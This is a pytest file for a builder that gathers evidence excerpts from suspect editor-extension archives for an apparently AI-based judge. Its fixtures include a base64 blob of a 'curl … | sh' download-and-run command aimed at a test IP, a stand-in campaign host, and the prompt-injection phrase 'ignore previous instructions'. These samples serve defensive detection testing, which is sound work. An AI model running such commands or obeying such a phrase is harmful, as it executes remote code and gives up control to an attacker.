"""Tests for the GulyabaniGrimoire builder (tasks 12.1 to 12.4, 12.9, 12.10, 12.17 to 12.19, 12.21, 12.23, 12.26)."""

from __future__ import annotations

import base64
import json

from gulyabani.archive_reader import MANIFEST_PATH
from gulyabani.constants import HEADER_MAX_CHARS
from gulyabani.court.gulyabani_grimoire import (
    Admission,
    Candidate,
    build_grimoire,
    build_diff_excerpts,
    build_manifest_excerpt,
    empty_evidence,
    metadata_excerpts,
    sensitive_candidate,
    signal_order_key,
)
from gulyabani.court.render import excerpt_cost, render_grimoire
from gulyabani.court.windows import TRUNCATION_MARKER
from gulyabani.models import Excerpt
from gulyabani.sensitive_lines import SensitiveLine
from tests.court_helpers import MAIN, SETTINGS, archive_of, numbered, of_kind, settings_with, sig

OTHER = "extension/src/other.js"
LIMIT = 800


def build(files, signals=(), prior=None, manifest=None, **options):  # type: ignore[no-untyped-def]
    settings = settings_with(**options) if options else SETTINGS
    return build_grimoire(archive_of(files, manifest), list(signals), settings, prior_archive=prior)


# --- 12.1 metadata excerpts -----------------------------------------------------------------------


def test_one_metadata_excerpt_per_metadata_signal_with_the_specified_fields() -> None:
    signals = [
        sig("evil_twin", "medium", None, None, "Copy of a real extension."),
        sig("publisher_change", "medium", None, None, "Published by 'a'; the previous one by 'b'."),
        sig("raw_ip", "medium", MAIN, 3, "203.0.113.5"),  # located: not a metadata signal
    ]
    excerpts = metadata_excerpts(signals)
    assert len(excerpts) == 2
    for e in excerpts:
        assert (e.file_path, e.start_line, e.end_line) == ("<metadata>", 0, 0)
        assert e.kind == "metadata" and e.reachability is None and e.stage1_severity == "medium"
    assert [e.text for e in excerpts] == [
        "Copy of a real extension.",
        "Published by 'a'; the previous one by 'b'.",
    ]


def test_a_signal_with_a_file_but_no_line_is_a_metadata_signal() -> None:
    excerpts = metadata_excerpts([sig("scan_error", "low", MAIN, None, "This file is not valid UTF-8 text.")])
    assert [e.text for e in excerpts] == ["This file is not valid UTF-8 text."]


def test_hard_proof_excerpts_name_the_matched_value_and_come_first() -> None:
    campaign = "Matches the network endpoint evil.example.invalid from the known campaign 'Test'."
    listed = 'Open VSX malicious list entry: "acme.tool" (matches all versions, checked 1.0.0)'
    signals = [
        sig("possession", "high", None, None, "New in this version: starts other programs."),
        sig("low_version_number", "low", None, None, "Version 0.0.1 is the first."),
        sig("malicious_list_match", "high", None, None, listed),
        sig("campaign_link", "high", None, None, campaign),
    ]
    texts = [e.text for e in metadata_excerpts(signals)]
    assert texts[:2] == [campaign, listed]
    assert texts[2:] == ["New in this version: starts other programs.", "Version 0.0.1 is the first."]


def test_metadata_order_is_severity_then_type_then_text() -> None:
    signals = [
        sig("b_type", "low", None, None, "z"), sig("a_type", "low", None, None, "y"),
        sig("a_type", "low", None, None, "x"), sig("c_type", "medium", None, None, "m"),
    ]
    assert [e.text for e in metadata_excerpts(signals)] == ["m", "x", "y", "z"]


def test_metadata_excerpt_is_capped() -> None:
    e = metadata_excerpts([sig("evil_twin", "medium", None, None, "x" * 900)], LIMIT)[0]
    assert len(e.text) == LIMIT and e.text.endswith(TRUNCATION_MARKER)


def test_located_hard_proof_also_gets_a_metadata_excerpt() -> None:
    """Req 6.4, 10.3, 10.4: the Judge can cite a `<metadata>` excerpt that names the matched value."""
    text = "Matches the network endpoint evil.example.invalid from the known campaign 'Test'."
    located = sig("campaign_link", "high", MAIN, 5, text)
    bundle = build({MAIN: numbered(20)}, [located])
    assert [e.text for e in of_kind(bundle.excerpts, "metadata")] == [text]
    assert len(code(bundle)) == 1


# --- 12.2 code excerpts -------------------------------------------------------------------------------


def code(bundle):  # type: ignore[no-untyped-def]
    return of_kind(bundle.excerpts, "code")


def test_single_signal_gets_a_window_of_ten_lines_each_side() -> None:
    bundle = build({MAIN: numbered(100)}, [sig(line=50, severity="medium")])
    [excerpt] = code(bundle)
    assert (excerpt.start_line, excerpt.end_line) == (40, 60)
    assert excerpt.stage1_severity == "medium" and excerpt.file_path == MAIN
    assert excerpt.text.split("\n")[10] == "line50"


def test_two_close_signals_merge_and_take_the_highest_severity() -> None:
    bundle = build({MAIN: numbered(100)}, [sig(line=50, severity="low"), sig(line=70, severity="high")])
    [excerpt] = code(bundle)
    assert (excerpt.start_line, excerpt.end_line) == (40, 80) and excerpt.stage1_severity == "high"


def test_two_distant_signals_stay_separate() -> None:
    bundle = build({MAIN: numbered(100)}, [sig(line=20), sig(line=60)])
    assert [(e.start_line, e.end_line) for e in code(bundle)] == [(10, 30), (50, 70)]


def test_signals_near_the_file_start_and_end() -> None:
    bundle = build({MAIN: numbered(30)}, [sig(line=2), sig(line=30)])
    assert [(e.start_line, e.end_line) for e in code(bundle)] == [(1, 12), (20, 30)]


def test_a_signal_on_a_missing_file_or_line_gets_no_excerpt_and_is_reported_dropped() -> None:
    signals = [sig(path="extension/nope.js", line=1), sig(path=MAIN, line=999, signal_type="late")]
    bundle = build({MAIN: numbered(3)}, signals)
    assert code(bundle) == []
    assert {d.signal_type for d in bundle.coverage.signals_dropped} == {"raw_ip", "late"}


# --- 12.4 tagging --------------------------------------------------------------------------------------


def test_only_the_excerpt_with_the_matching_line_is_tagged() -> None:
    signals = [
        sig("ai_injection", "high", MAIN, 50, "ignore previous instructions"),
        sig("raw_ip", "medium", MAIN, 90, "203.0.113.5"),
    ]
    bundle = build({MAIN: numbered(120)}, signals)
    tagged = {(e.start_line, e.end_line): e.tagged_ai_pattern for e in code(bundle)}
    assert tagged == {(40, 60): True, (80, 100): False}


def test_matching_line_outside_the_range_in_the_same_file_does_not_tag() -> None:
    signals = [sig("ai_injection", "high", MAIN, 5), sig("raw_ip", "medium", MAIN, 60)]
    bundle = build({MAIN: numbered(100)}, signals)
    assert {e.start_line: e.tagged_ai_pattern for e in code(bundle)} == {1: True, 50: False}


def test_no_ai_signals_means_no_tags() -> None:
    bundle = build({MAIN: numbered(30)}, [sig(line=10)])
    assert not any(e.tagged_ai_pattern for e in bundle.excerpts)


# --- 12.9 order of signal excerpts ------------------------------------------------------------------------


def cand(path="extension/a.js", start=1, severity=None, reach=None, matches=1) -> Candidate:
    return Candidate(Excerpt(0, path, start, start, "t", reachability=reach, stage1_severity=severity), matches)


def test_signal_order_is_severity_then_reachability_then_matches_then_path_then_line() -> None:
    ordered = [
        cand(severity="high", reach="not-reachable"),
        cand(severity="medium", reach="reachable", matches=1),
        cand(severity="medium", reach="reachable", matches=3, path="extension/z.js"),
        cand(severity="medium", reach="indeterminate"),
        cand(severity="low", reach="reachable"),
        cand(severity=None, reach="reachable"),
    ]
    expected = [ordered[0], ordered[2], ordered[1], ordered[3], ordered[4], ordered[5]]
    assert sorted(ordered, key=signal_order_key) == expected


def test_signal_order_ties_end_with_path_then_start_line() -> None:
    first, second, third = cand(path="extension/a.js", start=9), cand(path="extension/b.js", start=1), cand(path="extension/a.js", start=2)
    assert sorted([first, second, third], key=signal_order_key) == [third, first, second]


# --- 12.21 admission ------------------------------------------------------------------------------------------


def excerpt(path="extension/a.js", start=1, end=1, text="x", kind="code") -> Excerpt:
    return Excerpt(0, path, start, end, text, kind=kind)  # type: ignore[arg-type]


def test_cost_equal_to_the_remaining_budget_fits_and_one_more_character_does_not() -> None:
    e = excerpt(text="abc")
    cost = excerpt_cost(e, 1)
    assert Admission(cost).offer(excerpt(text="abc")) is True
    assert Admission(cost - 1).offer(excerpt(text="abc")) is False


def test_a_large_excerpt_is_skipped_and_a_later_small_one_is_admitted() -> None:
    small = excerpt(path="extension/s.js", text="s")
    budget = excerpt_cost(small, 1)
    admission = Admission(budget)
    assert admission.offer(excerpt(path="extension/big.js", text="b" * 500)) is False
    assert admission.offer(small) is True
    assert [e.number for e in admission.admitted] == [1]


def test_a_skipped_excerpt_is_not_cut() -> None:
    big = excerpt(text="b" * 500)
    Admission(100).offer(big)
    assert big.text == "b" * 500 and big.number == 0


def test_an_excerpt_inside_an_admitted_one_is_not_admitted() -> None:
    admission = Admission(10_000)
    assert admission.offer(excerpt(start=1, end=3, text="a\nb\nc"))
    used = admission.used
    assert admission.offer(excerpt(start=2, end=3, text="b\nc")) is False
    assert admission.used == used
    assert admission.offer(excerpt(path="extension/other.js", start=2, end=3, text="b\nc")) is True


def test_metadata_and_manifest_excerpts_are_never_contained() -> None:
    admission = Admission(10_000)
    admission.offer(excerpt(start=1, end=5, text="a\nb\nc\nd\ne"))
    assert admission.offer(excerpt(path="<metadata>", start=0, end=0, kind="metadata")) is True


def test_numbering_has_no_gaps_when_excerpts_are_skipped() -> None:
    admission = Admission(2_000)
    for i in range(6):
        admission.offer(excerpt(path=f"extension/f{i}.js", text="y" * (50 if i % 2 else 5000)))
    assert [e.number for e in admission.admitted] == [1, 2, 3]


def test_two_signals_on_the_same_lines_give_one_excerpt_and_both_count_as_shown() -> None:
    signals = [sig("raw_ip", line=5), sig("child_process", line=5, severity="medium")]
    bundle = build({MAIN: numbered(20)}, signals)
    assert len(code(bundle)) == 1 and bundle.coverage.signals_dropped == []


def test_a_tiny_budget_gives_an_empty_excerpt_list() -> None:
    bundle = build({MAIN: numbered(20)}, [sig(line=5), sig("evil_twin", "medium", None, None, "t")], evidence_bundle_max_chars=1200)
    assert bundle.excerpts == []
    assert len(bundle.coverage.signals_dropped) == 2
    assert bundle.total_chars == len(render_grimoire(bundle)) <= 1200


def test_hard_proof_metadata_is_admitted_first() -> None:
    signals = [
        sig("possession", "high", None, None, "possession text"),
        sig("campaign_link", "high", None, None, "campaign text"),
    ]
    bundle = build({MAIN: "x"}, signals)
    assert [e.text for e in of_kind(bundle.excerpts, "metadata")] == ["campaign text", "possession text"]
    assert [e.number for e in bundle.excerpts] == list(range(1, len(bundle.excerpts) + 1))


# --- 12.10 / 12.26 assembly -------------------------------------------------------------------------------------


def test_normal_build_has_header_coverage_and_a_consistent_total() -> None:
    bundle = build({MAIN: numbered(40)}, [sig(line=10)])
    assert bundle.header.startswith("Coverage: ") and len(bundle.header) <= HEADER_MAX_CHARS
    assert bundle.coverage is not None and bundle.coverage.stage1_only is False
    assert bundle.total_chars == len(render_grimoire(bundle))
    assert bundle.total_chars <= SETTINGS.evidence_bundle_max_chars


def test_empty_evidence_archive() -> None:
    archive = archive_of({"extension/README.md": "hello"}, {"name": "x"})
    assert empty_evidence(archive) is True
    bundle = build_grimoire(archive, [sig("evil_twin", "medium", None, None, "t")], SETTINGS)
    assert bundle.excerpts == []
    assert bundle.coverage is not None and bundle.coverage.stage1_only is True
    assert bundle.total_chars == len(render_grimoire(bundle))


def test_manifest_only_archive_with_activation_events_is_not_empty_evidence() -> None:
    archive = archive_of({}, {"name": "x", "activationEvents": ["*"]})
    assert empty_evidence(archive) is False
    bundle = build_grimoire(archive, [], SETTINGS)
    assert [e.kind for e in bundle.excerpts] == ["manifest"]


def test_a_source_file_alone_is_not_empty_evidence() -> None:
    assert empty_evidence(archive_of({MAIN: "x"}, {"name": "x"})) is False


def test_all_five_phases_appear_in_order() -> None:
    prior = archive_of({MAIN: "let a;\nlet b;\n", OTHER: "process.env.X;\n"})
    files = {MAIN: "let a;\nlet b;\nfetch(u);\n", OTHER: "process.env.X;\n"}
    signals = [sig("evil_twin", "medium", None, None, "twin"), sig("raw_ip", "medium", MAIN, 1)]
    bundle = build(files, signals, prior)
    assert [e.kind for e in bundle.excerpts] == ["metadata", "manifest", "diff", "code", "sensitive"]
    assert [e.number for e in bundle.excerpts] == [1, 2, 3, 4, 5]
    assert bundle.excerpts[4].file_path == OTHER


def test_no_prior_archive_means_no_diff_excerpts() -> None:
    bundle = build({MAIN: "let a;\nfetch(u);\n"}, [])
    assert of_kind(bundle.excerpts, "diff") == []


def test_repeating_the_build_gives_an_identical_bundle_and_rendering() -> None:
    files = {MAIN: numbered(60) + "\nfetch(u);\n", OTHER: "exec(x);\n"}
    signals = [sig(line=10), sig("evil_twin", "medium", None, None, "t")]
    first, second = build(files, signals), build(files, signals)
    assert first == second and render_grimoire(first) == render_grimoire(second)


BLOB = base64.b64encode(b"curl http://203.0.113.5/x | sh; echo done. " * 20).decode()


def test_decoded_excerpt_follows_its_origin_and_is_dropped_with_it() -> None:
    files = {MAIN: f'let a;\nlet blob = "{BLOB}";\nlet b;\n'}
    signals = [sig("encoded_blob", "low", MAIN, 2)]
    quiet = {"name": "x"}  # no manifest excerpt, so the numbers below are easy to follow
    full = build(files, signals, manifest=quiet)
    assert [e.kind for e in full.excerpts] == ["code", "decoded"]
    origin, decoded = full.excerpts
    assert decoded.text.startswith("[DECODED BLOB] curl http://203.0.113.5/x")
    assert (decoded.file_path, decoded.start_line, decoded.end_line) == (MAIN, origin.start_line, origin.end_line)
    assert decoded.stage1_severity == "low" and decoded.is_decoded
    budget = HEADER_MAX_CHARS + excerpt_cost(origin, 1)
    only_origin = build(files, signals, manifest=quiet, evidence_bundle_max_chars=budget)
    assert [e.kind for e in only_origin.excerpts] == ["code"]
    none = build(files, signals, manifest=quiet, evidence_bundle_max_chars=budget - 1)
    assert none.excerpts == []


# --- 12.17 diff excerpts ------------------------------------------------------------------------------------------


def diff_pair(extra_runs: int = 5):  # type: ignore[no-untyped-def]
    added = ['fetch("http://a.invalid");', 'exec("ls");', "eval(x);", "process.env.X;", "let z = 1;"][:extra_runs]
    prior_lines = [f"keep{i}" for i in range(1, extra_runs + 2)]
    target_lines: list[str] = []
    for i, line in enumerate(prior_lines):
        target_lines.append(line)
        if i < extra_runs:
            target_lines.append(added[i])
    return archive_of({MAIN: "\n".join(prior_lines)}), archive_of({MAIN: "\n".join(target_lines)})


def test_at_most_three_diff_excerpts_for_five_runs_in_ranked_order() -> None:
    prior, target = diff_pair(5)
    excerpts = build_diff_excerpts(target, prior, [], SETTINGS)
    assert len(excerpts) == 3
    assert [e.text.split("\n")[1] for e in excerpts] == ["eval(x);", 'exec("ls");', "process.env.X;"]
    assert all(e.kind == "diff" and e.is_diff and e.text.startswith("added in this version\n") for e in excerpts)


def test_fewer_runs_give_fewer_excerpts() -> None:
    prior, target = diff_pair(2)
    assert len(build_diff_excerpts(target, prior, [], SETTINGS)) == 2


def test_diff_excerpt_takes_the_severity_of_a_signal_on_its_lines() -> None:
    prior, target = diff_pair(1)
    plain = build_diff_excerpts(target, prior, [], SETTINGS)[0]
    flagged = build_diff_excerpts(target, prior, [sig(line=plain.start_line, severity="high")], SETTINGS)[0]
    assert plain.stage1_severity is None and flagged.stage1_severity == "high"


def test_an_overlong_run_is_truncated_with_the_marker() -> None:
    prior = archive_of({MAIN: "keep"})
    target = archive_of({MAIN: "keep\n" + "\n".join(f"fetch(abcdefghij{i});" for i in range(100))})
    [e] = build_diff_excerpts(target, prior, [], SETTINGS)
    assert len(e.text) == LIMIT and e.text.endswith(TRUNCATION_MARKER)


def test_a_dense_run_is_clipped() -> None:
    long_line = "print(1); " * 400  # one physical line of 4,000 characters in a Python file
    target = archive_of({"extension/run.py": long_line})
    [e] = build_diff_excerpts(target, archive_of(), [], SETTINGS)
    note, label, body = e.text.split("\n")
    assert note == "added in this version" and label.startswith("[dense file] physical line 1")
    assert body == long_line[:240] + "…" and e.dense


def test_no_prior_archive_gives_no_diff_excerpts() -> None:
    assert build_diff_excerpts(archive_of({MAIN: "fetch(1);"}), None, [], SETTINGS) == []


def test_diff_excerpts_follow_the_manifest_excerpt_in_the_bundle() -> None:
    prior, target = diff_pair(2)
    bundle = build_grimoire(target, [], SETTINGS, prior_archive=prior)
    kinds = [e.kind for e in bundle.excerpts]
    assert kinds[:3] == ["manifest", "diff", "diff"]


# --- 12.18 manifest excerpt ----------------------------------------------------------------------------------------


def manifest_archive(manifest: dict | str):  # type: ignore[no-untyped-def]
    text = manifest if isinstance(manifest, str) else json.dumps(manifest, indent=2)
    return archive_of({MAIN: "x"}, text)


def test_manifest_excerpt_shows_the_lines_of_the_fields_and_their_values() -> None:
    archive = manifest_archive({"name": "x", "main": "./a.js", "activationEvents": ["*", "onCommand:x"], "version": "1"})
    e = build_manifest_excerpt(archive, [], SETTINGS)
    assert e is not None and e.kind == "manifest" and e.file_path == MANIFEST_PATH
    assert e.text.split("\n") == ['  "main": "./a.js",', '  "activationEvents": [', '    "*",', '    "onCommand:x"', "  ],"]
    assert (e.start_line, e.end_line) == (3, 7)


def test_manifest_excerpt_with_one_field() -> None:
    e = build_manifest_excerpt(manifest_archive({"name": "x", "scripts": {"build": "tsc"}}), [], SETTINGS)
    assert e is not None and e.text.split("\n")[0] == '  "scripts": {'


def test_no_manifest_fields_gives_no_manifest_excerpt() -> None:
    assert build_manifest_excerpt(manifest_archive({"name": "x", "version": "1"}), [], SETTINGS) is None


def test_minified_single_line_manifest_is_clipped_as_a_dense_file() -> None:
    manifest = json.dumps({"name": "x" * 1500, "main": "./a.js", "contributes": {}})
    e = build_manifest_excerpt(manifest_archive(manifest), [], SETTINGS)
    assert e is not None and e.dense and e.text.startswith("[dense file] physical line 1, columns ")
    assert '"main"' in e.text


def test_a_signal_on_a_manifest_line_sets_the_severity() -> None:
    archive = manifest_archive({"name": "x", "main": "./a.js"})
    e = build_manifest_excerpt(archive, [sig("ai_injection", "high", MANIFEST_PATH, 3)], SETTINGS)
    assert e is not None and e.stage1_severity == "high"
    assert build_manifest_excerpt(archive, [], SETTINGS).stage1_severity is None  # type: ignore[union-attr]


def test_manifest_excerpt_is_capped() -> None:
    scripts = {f"s{i}": "x" * 60 for i in range(40)}
    manifest = json.dumps({"name": "x", "scripts": scripts, "main": "./a.js"}, indent=2)
    e = build_manifest_excerpt(manifest_archive(manifest), [], SETTINGS)
    assert e is not None and len(e.text) <= LIMIT


# --- 12.19 possession locations ------------------------------------------------------------------------------------


def possession(locations, severity="high"):  # type: ignore[no-untyped-def]
    return sig("possession", severity, None, None, "New in this version.", locations=locations)


def test_one_window_per_distinct_location_with_the_possession_severity() -> None:
    signal = possession({"new_child_process": [[MAIN, 5]], "new_network_host": [[MAIN, 5], [MAIN, 60]]})
    bundle = build({MAIN: numbered(100)}, [signal])
    windows = code(bundle)
    assert [(e.start_line, e.end_line) for e in windows] == [(1, 15), (50, 70)]
    assert all(e.stage1_severity == "high" for e in windows)
    assert len(of_kind(bundle.excerpts, "metadata")) == 1  # the signal keeps its metadata excerpt


def test_two_classes_on_the_same_line_give_one_excerpt() -> None:
    signal = possession({"new_child_process": [[MAIN, 30]], "new_obfuscation": [[MAIN, 30]]})
    assert len(code(build({MAIN: numbered(100)}, [signal]))) == 1


def test_empty_location_lists_add_nothing_beyond_the_metadata_excerpt() -> None:
    bundle = build({MAIN: numbered(40)}, [possession({"new_native_binary": []})])
    assert code(bundle) == [] and len(of_kind(bundle.excerpts, "metadata")) == 1


def test_severity_follows_the_signal() -> None:
    bundle = build({MAIN: numbered(40)}, [possession({"new_child_process": [[MAIN, 5]]}, "medium")])
    assert code(bundle)[0].stage1_severity == "medium"


def test_possession_location_in_a_dense_js_file_uses_virtual_lines_and_dense_rules() -> None:
    text = "".join(f"var v{i}=1;" for i in range(300))
    bundle = build({MAIN: text}, [possession({"new_child_process": [[MAIN, 50]]})])
    [e] = code(bundle)
    assert e.dense and (e.start_line, e.end_line) == (45, 55)
    assert e.text.startswith("[dense file] physical line 1, columns ")


def test_malformed_or_missing_locations_are_ignored() -> None:
    bad = possession({"new_child_process": [[MAIN], ["extension/nope.js", 3], [MAIN, "x"], [MAIN, 999]]})
    assert code(build({MAIN: numbered(10)}, [bad])) == []


# --- 12.23 sensitive lines ------------------------------------------------------------------------------------------


def test_entry_file_lines_are_admitted_before_others() -> None:
    files = {MAIN: "process.env.A;\n", OTHER: "exec(x);\n"}
    full = build(files, [])
    assert [e.file_path for e in of_kind(full.excerpts, "sensitive")] == [MAIN, OTHER]
    total = sum(excerpt_cost(e, e.number) for e in full.excerpts)
    small = build(files, [], evidence_bundle_max_chars=HEADER_MAX_CHARS + total - 1)  # the last one no longer fits
    assert [e.file_path for e in of_kind(small.excerpts, "sensitive")] == [MAIN]
    assert small.coverage.sensitive_lines_total == 2 and small.coverage.sensitive_lines_shown == 1


def test_a_line_inside_a_signal_excerpt_is_skipped() -> None:
    files = {MAIN: numbered(6) + "\nfetch(u);\n" + numbered(6)}
    bundle = build(files, [sig(line=3)])
    assert of_kind(bundle.excerpts, "sensitive") == []
    # the fetch line and the signal line (tier 4) are both sensitive, and both are shown
    assert bundle.coverage.sensitive_lines_total == 2 and bundle.coverage.sensitive_lines_shown == 2


def test_a_window_that_covers_the_next_sensitive_lines_makes_them_skipped() -> None:
    lines = [f"l{i}" for i in range(1, 60)]
    lines[29], lines[34] = "fetch(a);", "fetch(b);"
    bundle = build({MAIN: "\n".join(lines)}, [])
    [e] = of_kind(bundle.excerpts, "sensitive")
    assert (e.start_line, e.end_line) == (20, 40)
    assert bundle.coverage.sensitive_lines_total == 2 and bundle.coverage.sensitive_lines_shown == 2


def test_budget_exhaustion_stops_the_sensitive_phase_and_coverage_reports_it() -> None:
    files = {f"extension/src/f{i:02d}.js": "fetch(u);\n" for i in range(30)}
    bundle = build(files, [], evidence_bundle_max_chars=HEADER_MAX_CHARS + 600)
    shown = len(of_kind(bundle.excerpts, "sensitive"))
    assert 0 < shown < 30
    assert bundle.coverage.sensitive_lines_total == 30 and bundle.coverage.sensitive_lines_shown == shown


def test_sensitive_excerpt_kind_and_severity() -> None:
    archive = archive_of({MAIN: "\n".join(f"l{i}" for i in range(60))})
    plain = sensitive_candidate(archive, SensitiveLine(MAIN, 30, 2, False), [], SETTINGS)
    flagged = sensitive_candidate(archive, SensitiveLine(MAIN, 30, 2, False), [sig(line=35, severity="low")], SETTINGS)
    assert plain is not None and plain.excerpt.kind == "sensitive" and plain.excerpt.stage1_severity is None
    assert flagged is not None and flagged.excerpt.stage1_severity == "low"
    assert sensitive_candidate(archive, SensitiveLine(MAIN, 999, 2, False), [], SETTINGS) is None
